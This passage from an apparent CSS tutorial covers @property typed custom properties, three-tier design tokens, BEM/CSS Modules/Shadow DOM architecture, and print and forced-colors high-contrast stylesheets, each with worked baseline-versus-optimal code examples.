   - **Tier 1 — Primitive (Option) Tokens (`--teal-400`, `--slate-950`, `--space-4`):** Raw palette & scale values. **Components NEVER reference Tier 1 directly!** (Otherwise dark mode becomes impossible because `--slate-950` is always dark!)
   - **Tier 2 — Semantic (Decision) Tokens (`--bg-surface`, `--bg-elevated`, `--fg-primary`, `--fg-muted`, `--border-subtle`, `--accent-primary`):** Intent-named aliases pointing to Tier 1 primitives (or `light-dark()`). Switching themes remaps **only Tier 2**, re-theming 200 components simultaneously!
   - **Tier 3 — Component Tokens (`--btn-bg: var(--accent-primary)`, `--card-pad: var(--space-5)`):** Scoped override hooks for high-reuse components without exposing internal implementation details.

```text
Example 1: Three-Tier Design Token Flow Across Light, Dark & High-Contrast Themes

Tier 1 (Primitives — what colors exist)
  --slate-50: #f8fafc;   --slate-900: #0f172a;   --teal-400: #2dd4bf;   --teal-700: #0f766e;
         │
         ▼
Tier 2 (Semantics — what role they play; ONLY tier that changes per theme!)
  --surface-card:   light-dark(var(--slate-50),  var(--slate-900));
  --accent-action:  light-dark(var(--teal-700),  var(--teal-400));
         │
         ▼
Tier 3 (Component — zero theme conditionals inside component CSS!)
  .card { background: var(--card-bg, var(--surface-card)); }
  .btn  { background: var(--btn-bg,  var(--accent-action)); }
```

> **Analogy** 🏗️
>
> **Picture it — paint store swatches vs blueprint room specs**
>
> **Tier 1 Primitives** are hardware-store paint cans (`"eggshell-102"`, `"charcoal-900"`). **Tier 2 Semantic Tokens** are the architect's room schedule (`"ceiling-paint"`, `"trim-accent"`). If workers painted walls by hardcoding `"eggshell-102"` onto every blueprint page, switching to a dark cinema theme would require erasing 400 pages — pointing pages at `"wall-surface"` updates the whole building from one schedule table. And **`@property`** puts a keyed nozzle on each valve so nobody accidentally pumps `"16px"` into a `"<color>"` pipe!

> **Interactive animation:** `t38-at-property-tokens`

```javascript
// Exact CSS `@property` runtime type-validation & inheritance fallback resolver
function resolveTypedAtProperty(rawValue, spec, parentComputedValue) {
    const isValid =
        spec.syntax === "<angle>"
            ? /^-?\d+(\.\d+)?(deg|rad|turn)$/.test(rawValue)
            : spec.syntax === "<color>"
                ? /^#[0-9a-f]{6}$/i.test(rawValue)
                : true;
    if (isValid) return rawValue;
    return spec.inherits ? (parentComputedValue ?? spec.initialValue) : spec.initialValue;
}

// Invalid "--angle: banana" safely falls back to initial-value "0deg" instead of breaking conic-gradient!
console.log(
    resolveTypedAtProperty("banana", { syntax: "<angle>", inherits: false, initialValue: "0deg" }, "90deg")
); // 0deg
```

- **Strength — Unlocks smooth CSS interpolation on gradients, pure-CSS animated number counters (`syntax: "<integer>"` + `counter-reset`), and multi-stop color shifts.** Previously impossible without JavaScript `requestAnimationFrame`!
- **Weakness — `initial-value` rejects relative units like `em`/`rem`.** Keep `@property` `initial-value` in absolute units (`0px`, `0deg`, `0`, `#000000`) and override with `rem` in `:root` rules if needed.

> **Tip**
>
> Register high-frequency pointer/scroll custom properties (`--pointer-x`, `--pointer-y`) with **`inherits: false`** via `@property`: when JavaScript updates `card.style.setProperty("--pointer-x", ...)` at 120 Hz, `inherits: false` prevents the browser from dirtying style on the 80 child elements inside `card`!

### Questions

1. Smoothly Animated Rotating Gradient Border Card Using `@property --border-angle`

```text
Scenario: Animate a sleek `1px` rotating `conic-gradient` highlight border around an AI status card in pure CSS.
Explain why `@keyframes spin { to { --border-angle: 360deg; } }` fails completely without `@property` (snapping from `0deg` to `360deg` instantaneously at `50%`) and implement the typed `@property` solution with `inherits: false`.
```

#### 1. Baseline: Untyped `--border-angle` Custom Property **Snaps Discrete 0deg → 360deg (Zero Motion!)**

Untyped custom properties interpolate discretely at `50%` progress, and `0deg` looks identical to `360deg`, so the border sits completely frozen!

```html
<div class="ai-card-frozen">Frozen untyped gradient border</div>
```

```css
.ai-card-frozen {
    --border-angle: 0deg; /* Untyped string token -> browser cannot interpolate! */
    background: conic-gradient(from var(--border-angle), #2dd4bf, #c084fc, #2dd4bf);
    animation: borderSpin 4s linear infinite;
}
@keyframes borderSpin {
    to { --border-angle: 360deg; }
}
```

#### 2. Optimal: `@property --border-angle` (`syntax: "<angle>"`, `inherits: false`) + Dual `background-clip` Border **Silky 120fps Orbit**

Registering `<angle>` teaches the animation engine how to interpolate `0deg → 360deg` continuously, while `padding-box` + `border-box` layered backgrounds draw a crisp `1.5px` gradient border without extra wrapper `<div>`s!

```html
<article class="ai-card">
    <h3>Autonomous Triage Agent</h3>
    <p> Typed <code>@property --border-angle</code> orbits smoothly with zero extra DOM wrappers. </p>
</article>
```

```css
@property --border-angle {
    syntax: "<angle>";
    inherits: false; /* Avoids dirtying child <h3> and <p> styles every frame! */
    initial-value: 0deg;
}

@keyframes borderSpin {
    to {
        --border-angle: 360deg;
    }
}

.ai-card {
    padding: 1.25rem;
    border: 1.5px solid transparent;
    border-radius: 12px;
    background:
        linear-gradient(#11151a, #11151a) padding-box,
        conic-gradient(from var(--border-angle), #1e293b 60%, #2dd4bf 82%, #c084fc 95%, #1e293b) border-box;
}

@media (prefers-reduced-motion: no-preference) {
    .ai-card {
        animation: borderSpin 4s linear infinite;
    }
}
```

> **Interactive animation:** `q38-typed-gradient-spin`

2. Refactor Leaky Primitive-Coupled Components Into a 3-Tier Design Token System

```text
Scenario: Component files across a repository reference `--gray-900` and `--teal-300` directly (`background: var(--gray-900); color: var(--teal-300);`). When leadership asks for a Light Mode and an Enterprise Warm-Slate theme, 140 component files break! Refactor into Tier 1 Primitive → Tier 2 Semantic → Tier 3 Component tokens.
```

#### 1. Baseline: Components Referencing Tier-1 Primitives Directly **140 Files Locked to Dark Theme**

Renaming `--gray-900: #ffffff` to hack light mode turns `"gray-900"` into a lie and breaks dark tooltips that genuinely remain dark in light mode!

```css
.panel-coupled {
    background: var(--gray-900);
    border: 1px solid var(--gray-800);
    color: var(--teal-300);
}
```

#### 2. Optimal: Strict 3-Tier Token Indirection (`Primitive → Semantic → Component`) **Zero Component Edits Per Theme**

Keep Tier-1 primitives immutable truth, switch themes exclusively inside Tier-2 semantic tokens, and expose optional Tier-3 component hooks.

```html
<section class="ds-panel">
    <h3>Billing Overview</h3>
</section>
<!-- Toggling data-theme="light" | "dark" | "enterprise" re-themes all 140 components with 0 component CSS edits! -->
```

```css
/* Tier 1: Immutable Primitives (NEVER referenced directly by components) */
:root {
    color-scheme: light dark;
    --p-slate-50: #f8fafc;
    --p-slate-200: #e2e8f0;
    --p-slate-800: #1e293b;
    --p-slate-900: #0f172a;
    --p-teal-400: #2dd4bf;
    --p-teal-700: #0f766e;

    /* Tier 2: Semantic Decisions (ONLY tier remapped across themes!) */
    --surface-panel: light-dark(var(--p-slate-50), var(--p-slate-900));
    --border-subtle: light-dark(var(--p-slate-200), var(--p-slate-800));
    --accent-fg: light-dark(var(--p-teal-700), var(--p-teal-400));
}

[data-theme="light"] { color-scheme: light; }
[data-theme="dark"]  { color-scheme: dark; }

/* Tier 3: Component CSS reads Semantic tokens via optional Component API hooks */
.ds-panel {
    --_bg: var(--panel-bg, var(--surface-panel));
    --_border: var(--panel-border, var(--border-subtle));
    background: var(--_bg);
    border: 1px solid var(--_border);
    padding: 1.25rem;
    border-radius: 10px;
}

.ds-panel h3 {
    color: var(--accent-fg);
}
```

3. Pure-CSS Animated Integer Percentage Counter Using `@property` + `counter-reset`

```text
Scenario: Smoothly count a score badge visually from `0%` up to `98%` over `800ms` using pure CSS (`<integer>` `@property` + CSS `counter()`), with zero JavaScript `requestAnimationFrame` text mutations!
```

#### 1. Baseline: JS `requestAnimationFrame` Mutating `el.textContent` 60 Times/Sec **60 DOM Text Mutations**

Mutating `textContent` on every frame dirties DOM text nodes and floods MutationObservers/screen readers if inside a live container.

```javascript
// Imperative JS counter requires 48 textContent mutations over 800ms
const steps = [0, 25, 50, 75, 98].map((n) => `${n}%`);
console.log(steps.join(" -> ")); // 0% -> 25% -> 50% -> 75% -> 98%
```

#### 2. Optimal: Typed `@property --num` (`<integer>`) Driving `counter-reset` (With Static Accessible Label!) **Pure CSS Interpolation**

Interpolate `--num` as a typed `<integer>`, display it via `counter-reset: val var(--num)` + `::after { content: counter(val) "%" / ""; }`, and put the final `"98%"` value in `aria-label` so screen readers read `"98%"` cleanly once instead of stuttering intermediate numbers!

```html
<span class="score-counter" style="--target: 98" role="img" aria-label="Uptime score: 98%"></span>
<!-- Screen reader reads calm "Uptime score: 98%"; sighted view ticks 0% -> 98% smoothly in pure CSS! -->
```

```css
@property --num {
    syntax: "<integer>";
    inherits: false;
    initial-value: 0;
}

.score-counter {
    --num: var(--target, 0);
    font-variant-numeric: tabular-nums;
    font-weight: 700;
    counter-reset: score var(--num);
    transition: --num 800ms cubic-bezier(0.22, 1, 0.36, 1);
}

.score-counter::after {
    content: counter(score) "%" / "";
}
```

---

<a id="39-css-architecture-at-scale-and-shadow-dom"></a>

## 39. CSS Architecture at Scale: BEM, Utility-First, CSS Modules & Shadow DOM

### Theory

- **BEM Naming Contract** `.block__element--modifier` <!-- good -->
- **CSS Modules Hash** `.card_x9f2a` `(0, 1, 0)` <!-- great -->
- **Utility CSS Bundle Scaling** `O(1) Plateau (~12–25 KB)` <!-- great -->
- **Shadow DOM Style Piercing** `--custom-props + ::part()` <!-- great -->

In a 500-line stylesheet, *any* CSS convention works. In a 300-engineer product alive for eight years, global CSS suffers from **append-only fear**: nobody dares delete `.modal-header h3` because nobody knows which of 400 routes accidentally depends on it! Understanding the trade-offs of the four major CSS architectures — plus **Web Components Shadow DOM** encapsulation — lets you pick the right boundary for every codebase.

1. **Comparing the Four Production CSS Architectures:**
   1. **BEM (Block-Element-Modifier — `.card`, `.card__title`, `.card--featured`):** Keeps specificity completely flat at **`(0, 1, 0)`** by banning nested descendant chains (never `.card__header__title` — flatten to `.card__title`!). Zero build tool required; downside is manual naming discipline and linear CSS bundle growth as features accumulate.
   2. **CSS Modules (`Card.module.css` → `.title_a8f3c`):** Build-time lexical file scoping! Authors write clean `.title` at `(0, 1, 0)`, and bundlers rewrite class names with deterministic file hashes so two teams' `.title` classes can **never collide** — and deleting `Card.tsx` safely deletes `Card.module.css` with zero dead-CSS fear!
   3. **Utility-First CSS (Tailwind-style atomic classes + `@layer utilities`):** Maps single declarations (`flex items-center gap-3 p-4`) to pre-generated atomic classes. Because every new component reuses existing atomic classes, **total CSS bundle size plateaus asymptotically around `10–25 KB` gzipped** regardless of whether the app has 20 pages or 2,000 pages! Best paired with UI component primitives (`<Button>`, `<Card>`) so utility strings aren't copy-pasted across raw templates.
   4. **Runtime CSS-in-JS vs Zero-Runtime Build Extraction:** Traditional runtime CSS-in-JS serialized styles inside JS render loops and injected `<style>` tags during hydration (hurting INP and SSR streaming); modern systems prefer **zero-runtime** build extraction (CSS Modules, Vanilla Extract, Linaria, Tailwind) combined with native `--custom-properties` for dynamic runtime values!
2. **Web Components & Shadow DOM Encapsulation (`:host`, `::slotted()`, `::part()`, Constructable Stylesheets):**
   - Attaching a `shadowRoot` (`el.attachShadow({ mode: "open" })`) erects a **hard style firewall**: global page selectors (`.btn`, `h2`, `*`) **cannot leak in**, and internal component styles **cannot leak out**!
   - **What DOES cross the Shadow DOM boundary intentionally:**
     1. **Inherited properties & `--custom-properties` (`color`, `font-family`, `--brand-accent`)** flow straight through the shadow boundary automatically!
     2. **`:host` & `:host(.is-compact)`** inside the shadow stylesheet style the outer custom element `<acme-card>` itself (at low specificity so outer page layout rules like `acme-card { grid-column: span 2; }` still win!).
     3. **`::slotted(h3)`** styles top-level light-DOM children projected into `<slot>` (note: `::slotted()` only reaches **direct top-level slotted elements**, never nested grandchildren inside slotted markup!).
     4. **`part="button"` + `acme-dialog::part(button)`** exposes explicit, documented styling hooks to outer consumers while keeping internal DOM refactoring private!
     5. **`new CSSStyleSheet()` + `shadowRoot.adoptedStyleSheets = [sheet]`** shares **one parsed in-memory stylesheet instance** across 1,000 `<acme-badge>` instances with zero `<style>` tag duplication!

```text
Example 1: What Crosses vs Stops at a Web Component `#shadow-root` Boundary

Outer Document CSS:
  1. `button { background: red; }`               --> BLOCKED at #shadow-root!
  2. `acme-card { --card-accent: #2dd4bf; }`     --> PASSES THROUGH (inherited custom properties pierce Shadow DOM!)
  3. `acme-card::part(cta) { font-weight: 700; }`--> PASSES THROUGH ONLY to internal `<button part="cta">`!

Inside `#shadow-root` Adopted Stylesheet:
  4. `:host { display: block; contain: content; }`--> Styles `<acme-card>` host box (yields to outer layout rules!)
  5. `:host([hidden]) { display: none; }`         --> MANDATORY! Author `:host { display: block }` beats UA `[hidden]`!
  6. `::slotted([slot="title"]) { margin: 0; }`   --> Styles direct light-DOM `<h3 slot="title">` child!
```

> **Analogy** 🏠
>
> **Picture it — apartment building utilities vs interior paint**
>
> Global CSS is an open warehouse with zero walls. **Shadow DOM** builds private apartments: your neighbor repainting their living room (`button { background: red }`) never touches your kitchen, yet building-wide electricity and water (**inherited `font` and `--custom-properties`**) still pipe cleanly into every unit, and your front doorbell (**`part="cta"`**) exposes a deliberate public hook guests are allowed to press.

> **Interactive animation:** `t39-shadow-dom-architecture`

```javascript
// Exact Shadow DOM style encapsulation boundary rules
function canOuterCssStyleShadowNode(shadowNode, mechanism) {
    if (mechanism === "global-selector") return false; // Blocked by Shadow boundary!
    if (mechanism === "custom-property") return true;  // Inherited --vars flow straight through!
    if (mechanism === "::part") return Boolean(shadowNode.part); // Only explicit part="..." hooks!
    return false;
}

console.log([
    canOuterCssStyleShadowNode({ part: "cta" }, "global-selector"),
    canOuterCssStyleShadowNode({ part: "cta" }, "custom-property"),
    canOuterCssStyleShadowNode({ part: "cta" }, "::part"),
]); // [ false, true, true ]
```

- **Strength — `adoptedStyleSheets` parses CSS once for 5,000 Web Component instances.** Eliminates 5,000 cloned `<style>` nodes in memory.
- **Weakness — `:host { display: block; }` breaks the HTML `hidden` attribute on custom elements unless `:host([hidden]) { display: none; }` is declared!** Because `:host` author rules override the browser's User-Agent `[hidden] { display: none }` rule, every custom element stylesheet **must** include `:host([hidden]) { display: none !important; }`!

> **Warning**
>
> Never write `::slotted(div span)` expecting to style a nested `<span>` inside a slotted `<div>`! Per the CSS Scoping spec, `::slotted()` **only accepts a compound selector matching the top-level slotted element itself**, never descendant combinators.

### Questions

1. Fix a Custom Element `<acme-alert hidden>` Remaining Visible & Expose Clean Consumer Theme Hooks (`:host([hidden])` + `::part`)

```text
Scenario: A design-system Web Component `<acme-alert>` sets `:host { display: flex; gap: 12px; }` inside its Shadow DOM.
Two production bugs surface:
  1. When an app developer writes `<acme-alert hidden>`, the alert STILL renders visibly on screen!
  2. Consumers try `.app acme-alert button { border-radius: 999px; }` to round the dismiss button, and it silently fails.
Fix both inside the Shadow DOM contract.
```

#### 1. Baseline: `:host { display: flex }` Without `[hidden]` Guard + Unexposed Internal `<button>` **`hidden` Broken + Unstylable CTA**

`:host { display: flex }` beats User-Agent `[hidden] { display: none }`, and outer `.app acme-alert button` cannot pierce Shadow DOM.

```html
<acme-alert hidden>Still visible despite [hidden] attribute!</acme-alert>
```

```css
/* Inside ShadowRoot — BUG: overrides UA [hidden] { display: none }! */
:host {
    display: flex;
    gap: 12px;
}
```

#### 2. Optimal: `:host([hidden]) { display: none }` + `--alert-accent` Token + `part="dismiss"` Hook **Encapsulated & Extensible**

Always guard `:host([hidden])`, accept semantic `--alert-*` custom properties, and expose `part="dismiss"` for authorized structural overrides!

```html
<!-- Outer consumer markup -->
<acme-alert tone="warning">
    <strong slot="title">Quota at 90%</strong>
    <span>Upgrade storage before Friday.</span>
</acme-alert>
<!-- Shadow DOM internal template:
     <div class="body"><slot name="title"></slot><slot></slot></div>
     <button part="dismiss" type="button" aria-label="Dismiss">Close</button> -->
```

```css
/* Inside ShadowRoot adoptedStyleSheet */
:host {
    --_accent: var(--alert-accent, #f59e0b);
    display: flex;
    align-items: center;
    justify-content: space-between;
    gap: 0.75rem;
    padding: 0.875rem 1rem;
    border-inline-start: 3px solid var(--_accent);
    background: #171c22;
}

/* Mandatory on EVERY custom element setting :host { display: ... }! */
:host([hidden]) {
    display: none !important;
}

::slotted([slot="title"]) {
    font-weight: 700;
}

/* Outer consumer CSS can cleanly customize explicit parts & tokens without breaking encapsulation:
   acme-alert { --alert-accent: #2dd4bf; }
   acme-alert::part(dismiss) { border-radius: 999px; } */
```

> **Interactive animation:** `q39-shadow-encapsulation`

2. Flatten Deeply Nested BEM Anti-Pattern (`.card__header__meta__author`) Into Maintainable `(0, 1, 0)` Selectors

```text
Scenario: Developers mirrored every HTML nesting level into BEM class names (`.card .card__header .card__header__meta .card__header__meta__author`), creating specificity `(0, 4, 0)` and breaking CSS whenever `<div class="card__header__meta">` is unwrapped during a layout refactor! Fix both the naming and selector specificity.
```

#### 1. Baseline: Mirroring DOM Depth in BEM (`block__el1__el2__el3`) + Chained Selectors **`(0, 4, 0)` Coupled to DOM Tree**

BEM elements belong to the **Block**, never to intermediate parent Elements!

```html
<article class="card">
    <header class="card__header">
        <div class="card__header__meta">
            <span class="card__header__meta__author">Ada</span>
        </div>
    </header>
</article>
```

```css
.card .card__header .card__header__meta .card__header__meta__author {
    color: #94a3b8; /* Specificity (0, 4, 0) + breaks if wrapper div moves! */
}
```

#### 2. Optimal: Flat Block-Owned Elements (`.card__author`) at Single-Class `(0, 1, 0)` **Decoupled From Internal Wrapper Changes**

Every element inside `.card` is simply `.card__<role>`, matched by a single `(0, 1, 0)` class selector!

```html
<article class="card card--featured">
    <header class="card__header">
        <span class="card__author">Ada</span>
    </header>
</article>
<!-- Moving .card__author from header to footer requires ZERO CSS edits! -->
```

```css
.card {
    padding: 1.25rem;
}

.card__author {
    color: #94a3b8; /* Flat (0, 1, 0) */
}

.card--featured .card__author {
    color: #2dd4bf; /* Clean (0, 2, 0) block-state override */
}
```

3. Replace Runtime Style-Tag Injection Per Mouse Frame With Zero-Runtime Static CSS + Inline `--vars`

```text
Scenario: A spotlight card generates a new `<style>.card-8821 { background: radial-gradient(circle at 142px 88px, ...) }</style>` rule in JS on every `pointermove` event — parsing 120 CSS rules per second on the main thread! Refactor to zero-runtime static CSS driven by 2 non-inheriting custom properties.
```

#### 1. Baseline: Runtime CSS Rule Generation on `pointermove` **120 CSSOM Parse + Recalc Spikes/Sec**

Re-parsing stylesheet text on every pointer event stalls INP and balloons CSSOM rule tables.

```javascript
// Anti-pattern: stringifying & injecting new CSS class rules on every mouse move
const dynamicRule = `.card-dyn-142-88 { background: radial-gradient(circle at 142px 88px, #2dd4bf22, transparent); }`;
console.log(dynamicRule.length); // 99
```

#### 2. Optimal: Static Stylesheet Rule + `@property` (`inherits: false`) `--spot-x` / `--spot-y` **Zero CSS Rule Parsing**

Compile the stylesheet **once** at build time and update only two non-inheriting pixel variables via `el.style.setProperty`!

```html
<article class="spotlight-card" style="--spot-x: 142px; --spot-y: 88px">
    <h3>Zero-Runtime Spotlight</h3>
</article>
```

```css
@property --spot-x {
    syntax: "<length>";
    inherits: false;
    initial-value: -999px;
}
@property --spot-y {
    syntax: "<length>";
    inherits: false;
    initial-value: -999px;
}

.spotlight-card {
    background:
        radial-gradient(240px circle at var(--spot-x) var(--spot-y), rgb(45 212 191 / 0.14), transparent 70%),
        #11151a;
}
```

---

<a id="40-print-stylesheets-and-forced-colors"></a>

## 40. Print Stylesheets (`@media print`), Paged Media & `forced-colors` High Contrast

### Theory

- **Windows High Contrast Query** `@media (forced-colors: active)` <!-- great -->
- **`box-shadow` in Forced Colors** `STRIPPED (0px Invisible!)` <!-- bad -->
- **Transparent Outline Trick** `outline: 2px solid transparent` <!-- great -->
- **Keep Card Together on Page** `break-inside: avoid` <!-- great -->

Enterprise invoices, incident postmortems, medical records, and technical guides are printed or exported to PDF every single day — and millions of low-vision Windows users browse with **Contrast Themes (`forced-colors: active`)** enabled, where the operating system **strips author `background-color`, `color`, and `box-shadow` values** and replaces them with user-chosen high-contrast system colors!

1. **Resilience in `forced-colors: active` (Windows High Contrast Mode):**
   - When `forced-colors: active` engages, the browser forces every element onto strict **CSS System Color Keywords** (`Canvas` background, `CanvasText` foreground, `LinkText` links, `ButtonFace` / `ButtonText` buttons, `Highlight` / `HighlightText` selection & active states, `GrayText` disabled controls) and **strips `box-shadow` and `background-image` gradients**!
   - **Two Silent Failures That Break Apps in High Contrast Mode:**
     1. **Custom focus rings built solely with `outline: none; box-shadow: 0 0 0 3px #38bdf8;`:** Because `box-shadow` is stripped and `outline` was set to `none`, keyboard users lose **100% of focus visibility**! **The universal 1-line fix:** write **`outline: 2px solid transparent;`** instead of `outline: none`! In normal mode `transparent` is invisible (so your pretty `box-shadow` shows); in `forced-colors: active`, the OS overrides `transparent` onto bright `CanvasText` / `Highlight` automatically!
     2. **Borderless cards & toggle switches relying purely on `background-color`:** Because custom surface colors collapse to uniform `Canvas`, borderless cards, modals, and toggle knobs disappear into the background unless given **`border: 1px solid transparent`** (which lights up automatically in `forced-colors`!).
   - Reserve `forced-color-adjust: none` strictly for elements where literal color *is* the data itself (e.g., an e-commerce paint/shirt color swatch!).
2. **Production Print Stylesheets (`@media print` & `@page`):**
   - Hide navigation chrome, sidebars, sticky toolbars, and interactive buttons (`display: none !important`).
   - Switch dark-mode pages (`#0b0d10`) to crisp black ink (`#000`) on white paper (`#fff`) so users don't drain an entire black toner cartridge (and remember browsers strip background fills on print unless `print-color-adjust: exact` is set on essential status badges/charts).
   - Prevent awkward mid-card, mid-code-block, and orphaned-heading page cuts with **`break-inside: avoid`** on `.card`, `pre`, `figure`, `tr` and **`break-after: avoid`** on `h1`–`h4`!
   - Expand external URLs inline for paper readers where helpful (`a[href^="https://"]::after { content: " (" attr(href) ")"; }`) and configure margins via `@page { margin: 18mm; }`.

```text
Example 1: What Survives vs Disappears Under `@media (forced-colors: active)`

  Author Declaration                          Normal Theme            Forced-Colors (Windows High Contrast)
  ---------------------------------------------------------------------------------------------------------
  1. outline: none; box-shadow: 0 0 0 3px...  Pretty blue glow        INVISIBLE! (box-shadow stripped, outline=none!)
  2. outline: 2px solid transparent;          Invisible (shows glow)  CRISP 2px HIGH-CONTRAST SYSTEM RING!
  3. background: #1e293b; border: 0;          Subtle dark card        INVISIBLE! (merges into flat Canvas!)
  4. background: #1e293b; border: 1px solid transparent;              CRISP 1px HIGH-CONTRAST CARD BORDER!
```

> **Analogy** 🔦
>
> **Picture it — night-vision thermal goggles (`forced-colors`)**
>
> Windows Contrast Themes view your page through **high-contrast thermal goggles** that erase decorative paint shades (`background-color`) and soft glowing halos (`box-shadow`), tracing **only physical structural edges** (`border`, `outline`, SVG `currentColor` strokes, and text). Giving borderless pills `border: 1px solid transparent` and custom focus states `outline: 2px solid transparent` engraves crisp physical seams that stay invisible in daylight and light up instantly through thermal goggles!

> **Interactive animation:** `t40-forced-colors-print`

```javascript
// Verifies whether a custom UI state indicator survives Windows High Contrast (`forced-colors: active`)
function survivesForcedColors(styles) {
    // box-shadow and subtle background-color diffs are stripped; borders and non-none outlines survive!
    return Boolean(styles.outlineStyle !== "none" || styles.borderWidthPx > 0);
}

console.log(survivesForcedColors({ outlineStyle: "none", borderWidthPx: 0, boxShadow: "0 0 0 3px #38bdf8" }));
// false (WCAG 2.4.7 failure in High Contrast Mode!)
console.log(survivesForcedColors({ outlineStyle: "solid", borderWidthPx: 1, boxShadow: "0 0 0 3px #38bdf8" }));
// true  (`2px solid transparent` outline & `1px solid transparent` border light up!)
```

- **Strength — `transparent` borders and outlines cost zero extra media queries.** Adding `border: 1px solid transparent` to cards/modals/toggles makes them High-Contrast-ready automatically without changing a single pixel of your normal light/dark design!
- **Weakness — Flex/Grid full-screen `overflow: auto` app shells clip printed pages to Page 1!** If `body` or `.app-shell` sets `block-size: 100dvh; overflow: hidden;` with an inner scrolling `<main>`, printing the page **only prints the visible 800px screen and cuts off pages 2–15**! Always reset `.app-shell, main { block-size: auto !important; overflow: visible !important; display: block; }` inside `@media print`!

> **Warning**
>
> Always test **Cmd/Ctrl + P (Print Preview)** on dashboard shells! Fixed `100dvh` + `overflow-y: auto` wrappers are the #1 reason enterprise invoice and report pages print only the first viewport screen and truncate the rest of the document.

### Questions

1. Fix Disappearing Custom Toggle Switch & Focus Ring in Windows High Contrast Mode (`forced-colors`)

```text
Scenario: A custom checkbox toggle switch hides `<input type="checkbox">` visually, draws `.track { background: #334155 }` (`#2dd4bf` when checked) with `.thumb { background: #fff }`, and uses `outline: none; box-shadow: 0 0 0 3px #2dd4bf` on focus.
Bug in Windows Contrast Themes (`forced-colors: active`): `.track`, `.thumb`, checked state, AND focus ring ALL turn into invisible black-on-black `Canvas`! Fix all four cleanly.
```

#### 1. Baseline: Color-Only Track/Thumb + `outline: none` **100% Invisible Switch in High Contrast**

Stripping `background-color` and `box-shadow` leaves zero pixels distinguishing track, thumb, checked state, or focus!

```html
<label class="switch-broken">
    <input type="checkbox" checked />
    <span class="track"><span class="thumb"></span></span>
    <span>Enable Automatic Failover</span>
</label>
```

```css
.switch-broken input:focus-visible + .track {
    outline: none;
    box-shadow: 0 0 0 3px #2dd4bf; /* Stripped in forced-colors! */
}
.switch-broken .track { background: #334155; }
.switch-broken .thumb { background: #ffffff; }
```

#### 2. Optimal: `transparent` Borders + `transparent` Focus Outline + `Highlight` System Color in `forced-colors` **100% Visible Everywhere**

Add `border: 1px solid transparent` to `.track`, `outline: 2px solid transparent` on `:focus-visible`, and map `.thumb` / checked fill to `CanvasText` / `Highlight` under `@media (forced-colors: active)`!

```html
<label class="switch">
    <input class="sr-only" type="checkbox" checked />
    <span class="switch-track" aria-hidden="true"><span class="switch-thumb"></span></span>
    <span>Enable Automatic Failover</span>
</label>
<!-- Normal theme: sleek teal pill + glow | Forced-colors: crisp system border, Highlight fill, & focus ring! -->
```

```css
.switch {
    display: inline-flex;
    align-items: center;
    gap: 0.625rem;
    cursor: pointer;
}

.switch-track {
    display: inline-flex;
    align-items: center;
    inline-size: 42px;
    block-size: 24px;
    padding: 2px;
    border-radius: 999px;
    background: #334155;
    border: 1px solid transparent; /* Becomes visible border in forced-colors! */
    transition: background-color 150ms ease;
}

.switch-thumb {
    inline-size: 18px;
    block-size: 18px;
    border-radius: 50%;
    background: #f8fafc;
    border: 1px solid transparent;
    transition: transform 150ms ease;
}

.switch input:checked + .switch-track {
    background: #0d9488;
}
.switch input:checked + .switch-track .switch-thumb {
    transform: translateX(18px);
}

.switch input:focus-visible + .switch-track {
    outline: 2px solid transparent; /* Invisible normally, bright system outline in forced-colors! */
    outline-offset: 2px;
    box-shadow: 0 0 0 3px rgb(45 212 191 / 0.35);
}

@media (forced-colors: active) {
    .switch-thumb {
        background: CanvasText;
    }
    .switch input:checked + .switch-track {
        background: Highlight;
    }
    .switch input:checked + .switch-track .switch-thumb {
        background: HighlightText;
    }
}
```

> **Interactive animation:** `q40-forced-colors-switch`

2. Fix a `100dvh` Dashboard Report That Prints Only Page 1 and Cuts Tables in Half (`@media print`)

```text
Scenario: Clicking `"Print Incident Postmortem"` on a dark `#0b0d10` dashboard (`height: 100dvh; overflow: hidden` with scrolling `<main>`) prints a single truncated 1-page black sheet with sticky nav covering paragraph 1 and `<pre>` blocks sliced mid-line across page breaks! Write the complete `@media print` & `@page` stylesheet.
```

#### 1. Baseline: Unadapted `100dvh` Overflow App Shell **Truncates Pages 2–10 on Print!**

Paged media treats `height: 100dvh; overflow: hidden` literally as one 1-page clipping box!

```css
.app-shell {
    display: grid;
    grid-template-columns: 240px 1fr;
    block-size: 100dvh;
    overflow: hidden;
}
```

#### 2. Optimal: Unclip Scroll Shell + Strip Chrome + Invert Ink + `break-inside: avoid` **Clean Multi-Page PDF**

Reset layout containers to auto block flow, hide UI chrome, enforce black-on-white high-contrast print typography, and guard headings, cards, figures, and code blocks against awkward page splits.

```html
<div class="app-shell">
    <aside class="app-nav">Sidebar (hidden in print)</aside>
    <main class="report-main">
        <h1>Incident #408 Postmortem</h1>
        <pre><code>Root cause timeline...</code></pre>
    </main>
</div>
```

```css
@page {
    size: A4;
    margin: 18mm 16mm;
}

@media print {
    .app-nav,
    .site-header,
    .action-toolbar,
    button {
        display: none !important;
    }

    html,
    body,
    .app-shell,
    .report-main {
        display: block !important;
        block-size: auto !important;
        overflow: visible !important;
        background: #ffffff !important;
        color: #000000 !important;
    }

    h1,
    h2,
    h3,
    h4 {
        break-after: avoid;
        color: #000000 !important;
    }

    pre,
    figure,
    blockquote,
    tr {
        break-inside: avoid;
    }

    pre {
        white-space: pre-wrap; /* Wraps long log lines instead of clipping off right paper edge! */
        border: 1px solid #cbd5e1;
    }
}
```

3. Preserve Actual Product Color Swatches Inside `forced-colors: active` (`forced-color-adjust: none`)

```text
Scenario: On an apparel checkout page, three color-picker radio swatches ("Navy", "Emerald", "Crimson") get flattened to uniform `Canvas` by Windows High Contrast Mode, making all three look identical visually! Opt ONLY the literal color chip out of forced-colors flattening while keeping accessible labels and checked rings intact.
```

#### 1. Baseline: Unadjusted Color Swatch Divs **All Three Swatches Flatten to Identical Black!**

Forced-colors overrides `background-color` on `.swatch-chip`, erasing the literal product color preview.

```html
<label><input type="radio" name="shirt" /> <span class="chip-bug" style="background: #dc2626"></span> Crimson</label>
```

```css
.chip-bug {
    inline-size: 20px;
    block-size: 20px;
}
```

#### 2. Optimal: Targeted `forced-color-adjust: none` Strictly on `.swatch-chip` + Visible Text Label **True Swatch Color + Accessible Ring**

Opt only the small `20×20px` preview dot out of color overriding via `forced-color-adjust: none`, paired with a `CanvasText` border so dark navy chips remain visible on black `Canvas`!

```html
<label class="swatch-option">
    <input type="radio" name="shirt" value="crimson" checked />
    <span class="swatch-chip" style="background: #dc2626" aria-hidden="true"></span>
    <span>Crimson</span>
</label>
```

```css
.swatch-chip {
    display: inline-block;
    inline-size: 20px;
    block-size: 20px;
    border-radius: 50%;
    border: 1px solid CanvasText;
